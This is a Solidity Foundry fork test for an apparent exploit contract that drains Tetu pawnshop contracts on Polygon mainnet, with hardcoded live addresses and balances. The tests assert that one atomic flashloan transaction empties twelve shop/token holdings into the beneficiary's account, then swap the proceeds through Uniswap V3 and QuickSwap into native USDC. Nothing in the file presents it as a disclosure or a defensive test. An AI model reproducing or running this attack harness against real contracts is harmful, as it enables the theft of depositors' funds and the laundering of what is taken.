// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {TetuPawnshopDrain, TetuAtomicDeployer} from "../src/TetuPawnshopDrain.sol";

interface IERC20T {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ITetuT {
    function controller() external view returns (address);
    function openPosition(address,uint256,uint256,address,uint256,uint256,uint256) external returns (uint256);
}

interface IControllerT {
    function isAllowedUser(address) external view returns (bool);
}


interface ISwapRouterV3 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

interface IQuickSwapRouterV2 {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

contract TetuForkTest is Test {
    address constant SHOP_MAIN = 0x0c9FA52D7Ed12a6316d3738c80931eCbC6C49907;
    address constant SHOP_102A = 0xe57527957CC0DF30D9B102AAdbB9Ff7d04469279;
    address constant SHOP_103B = 0x77E3012dD1d768B4897AB20062722c078B388297;
    address constant SHOP_105B = 0xDeABAd6Cf2Ffc7357651D0C52739536e89870532;
    address constant SHOP_110_RESTRICTED = 0x603cd28b7feb303b980462Fd80BD2D1A516a642e;
    address constant TETU = 0x255707B70BF90aa112006E1b07B9AeA6De021424;
    address constant USDC_E = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address constant USDT = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant DAI = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address constant UNI = 0xb33EaAd8d922B1083446DC23f610c2567fB5180f;
    address constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;

    address constant USDC_NATIVE = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant SWAP_ROUTER_V3 = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
    address constant QUICKSWAP_ROUTER = 0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff;

    uint256 constant AMT_TETU = 999_753_200_000_000_000_004;

    function setUp() public {
        uint256 pin = vm.envUint("PIN_BLOCK");
        if (pin == 0) {
            vm.createSelectFork(vm.envString("POLYGON_RPC_URL"));
        } else {
            vm.createSelectFork(vm.envString("POLYGON_RPC_URL"), pin);
        }
    }

    function test_live_pin_state() public {
        emit log_named_uint("fork_block", block.number);
        assertEq(IERC20T(USDC_E).balanceOf(SHOP_105B), 8_360_000);
        assertEq(IERC20T(USDC_E).balanceOf(SHOP_102A), 5_000_000);
        assertEq(IERC20T(USDC_E).balanceOf(SHOP_103B), 113_000);
        assertEq(IERC20T(USDT).balanceOf(SHOP_105B), 1_100_000);
        assertEq(IERC20T(USDT).balanceOf(SHOP_102A), 1_000_010);
        assertEq(IERC20T(USDT).balanceOf(SHOP_103B), 1_000_000);
        assertEq(IERC20T(DAI).balanceOf(SHOP_102A), 1_600_000_000_000_000);
        assertEq(IERC20T(UNI).balanceOf(SHOP_105B), 1_100_000_000_000_000_100);
        assertEq(IERC20T(WPOL).balanceOf(SHOP_105B), 1_000_000_000_000_000_000);
        assertEq(IERC20T(TETU).balanceOf(SHOP_105B), 591_750_000_000_000_000_000);
        assertEq(IERC20T(TETU).balanceOf(SHOP_102A), 11_002_200_000_000_000_004);
        assertEq(IERC20T(TETU).balanceOf(SHOP_103B), 397_001_000_000_000_000_000);
    }

    function test_atomic_single_tx_flashloan_drain() public {
        uint256 g0 = gasleft();
        new TetuAtomicDeployer();
        uint256 used = g0 - gasleft();
        emit log_named_uint("atomic_deploy_tx_gas", used);

        // All 12 target (shop, token) pairs are drained to zero.
        assertEq(IERC20T(USDC_E).balanceOf(SHOP_105B), 0);
        assertEq(IERC20T(USDC_E).balanceOf(SHOP_102A), 0);
        assertEq(IERC20T(USDC_E).balanceOf(SHOP_103B), 0);
        assertEq(IERC20T(USDT).balanceOf(SHOP_105B), 0);
        assertEq(IERC20T(USDT).balanceOf(SHOP_102A), 0);
        assertEq(IERC20T(USDT).balanceOf(SHOP_103B), 0);
        assertEq(IERC20T(DAI).balanceOf(SHOP_102A), 0);
        assertEq(IERC20T(UNI).balanceOf(SHOP_105B), 0);
        assertEq(IERC20T(WPOL).balanceOf(SHOP_105B), 0);
        assertEq(IERC20T(TETU).balanceOf(SHOP_105B), 0);
        assertEq(IERC20T(TETU).balanceOf(SHOP_102A), 0);
        assertEq(IERC20T(TETU).balanceOf(SHOP_103B), 0);

        // Beneficiary (this test contract) receives all profit.
        uint256 usdcE = IERC20T(USDC_E).balanceOf(address(this));
        emit log_named_uint("final_usdc_e", usdcE);
        emit log_named_uint("final_usdt", IERC20T(USDT).balanceOf(address(this)));
        emit log_named_uint("final_dai", IERC20T(DAI).balanceOf(address(this)));
        emit log_named_uint("final_uni", IERC20T(UNI).balanceOf(address(this)));
        emit log_named_uint("final_wpol", IERC20T(WPOL).balanceOf(address(this)));
        emit log_named_uint("final_tetu", IERC20T(TETU).balanceOf(address(this)));

        assertEq(IERC20T(USDT).balanceOf(address(this)), 3_100_010);
        assertEq(IERC20T(DAI).balanceOf(address(this)), 1_600_000_000_000_000);
        assertEq(IERC20T(UNI).balanceOf(address(this)), 1_100_000_000_000_000_100);
        assertEq(IERC20T(WPOL).balanceOf(address(this)), 1_000_000_000_000_000_000);
        assertEq(IERC20T(TETU).balanceOf(address(this)), 2 * AMT_TETU);
        // USDC.e = 13.473 USDC.e drain minus cost of exact 999.7532 TETU swap (~0.021 USDC.e)
        assertGt(usdcE, 13_450_000);
        assertLt(usdcE, 13_473_000);
    }

    function test_restricted_shop_reverts_not_allowed() public {
        address controller = ITetuT(SHOP_110_RESTRICTED).controller();
        assertFalse(IControllerT(controller).isAllowedUser(address(this)));
        vm.expectRevert();
        ITetuT(SHOP_110_RESTRICTED).openPosition(TETU, 1, 0, USDC_E, 0, 1, 0);
    }

    function test_non_owner_cannot_call_drain_run() public {
        TetuPawnshopDrain drain = new TetuPawnshopDrain(address(this));
        vm.prank(address(0xBEEF));
        vm.expectRevert(TetuPawnshopDrain.NotOwner.selector);
        drain.run();
    }

    function test_state_check_reverts_after_drain() public {
        new TetuAtomicDeployer();
        TetuPawnshopDrain d = new TetuPawnshopDrain(address(this));
        vm.expectRevert(TetuPawnshopDrain.StateChanged.selector);
        d.checkState();
    }

    function test_exit_swaps_to_native_usdc() public {
        new TetuAtomicDeployer();

        uint256 g0 = gasleft();
        IERC20T(USDC_E).approve(SWAP_ROUTER_V3, type(uint256).max);
        IERC20T(USDT).approve(SWAP_ROUTER_V3, type(uint256).max);
        IERC20T(UNI).approve(SWAP_ROUTER_V3, type(uint256).max);
        IERC20T(WPOL).approve(SWAP_ROUTER_V3, type(uint256).max);
        IERC20T(TETU).approve(QUICKSWAP_ROUTER, type(uint256).max);

        // USDT -> native USDC (V3 0.01%)
        ISwapRouterV3(SWAP_ROUTER_V3).exactInputSingle(
            ISwapRouterV3.ExactInputSingleParams({
                tokenIn: USDT, tokenOut: USDC_NATIVE, fee: 100, recipient: address(this),
                deadline: block.timestamp, amountIn: IERC20T(USDT).balanceOf(address(this)),
                amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        // UNI -> USDC.e (V3 0.3%)
        ISwapRouterV3(SWAP_ROUTER_V3).exactInputSingle(
            ISwapRouterV3.ExactInputSingleParams({
                tokenIn: UNI, tokenOut: USDC_E, fee: 3000, recipient: address(this),
                deadline: block.timestamp, amountIn: IERC20T(UNI).balanceOf(address(this)),
                amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        // WPOL -> USDC.e (V3 0.05%)
        ISwapRouterV3(SWAP_ROUTER_V3).exactInputSingle(
            ISwapRouterV3.ExactInputSingleParams({
                tokenIn: WPOL, tokenOut: USDC_E, fee: 500, recipient: address(this),
                deadline: block.timestamp, amountIn: IERC20T(WPOL).balanceOf(address(this)),
                amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        // TETU -> USDC.e (QuickSwap V2 0.3%)
        address[] memory tetuPath = new address[](2);
        tetuPath[0] = TETU;
        tetuPath[1] = USDC_E;
        IQuickSwapRouterV2(QUICKSWAP_ROUTER).swapExactTokensForTokens(
            IERC20T(TETU).balanceOf(address(this)), 0, tetuPath, address(this), block.timestamp
        );
        // All USDC.e -> native USDC (V3 0.01%)
        ISwapRouterV3(SWAP_ROUTER_V3).exactInputSingle(
            ISwapRouterV3.ExactInputSingleParams({
                tokenIn: USDC_E, tokenOut: USDC_NATIVE, fee: 100, recipient: address(this),
                deadline: block.timestamp, amountIn: IERC20T(USDC_E).balanceOf(address(this)),
                amountOutMinimum: 0, sqrtPriceLimitX96: 0
            })
        );
        uint256 used = g0 - gasleft();
        emit log_named_uint("exit_swap_gas", used);
        emit log_named_uint("final_native_usdc", IERC20T(USDC_NATIVE).balanceOf(address(this)));
        emit log_named_uint("leftover_dai", IERC20T(DAI).balanceOf(address(this)));
    }
}
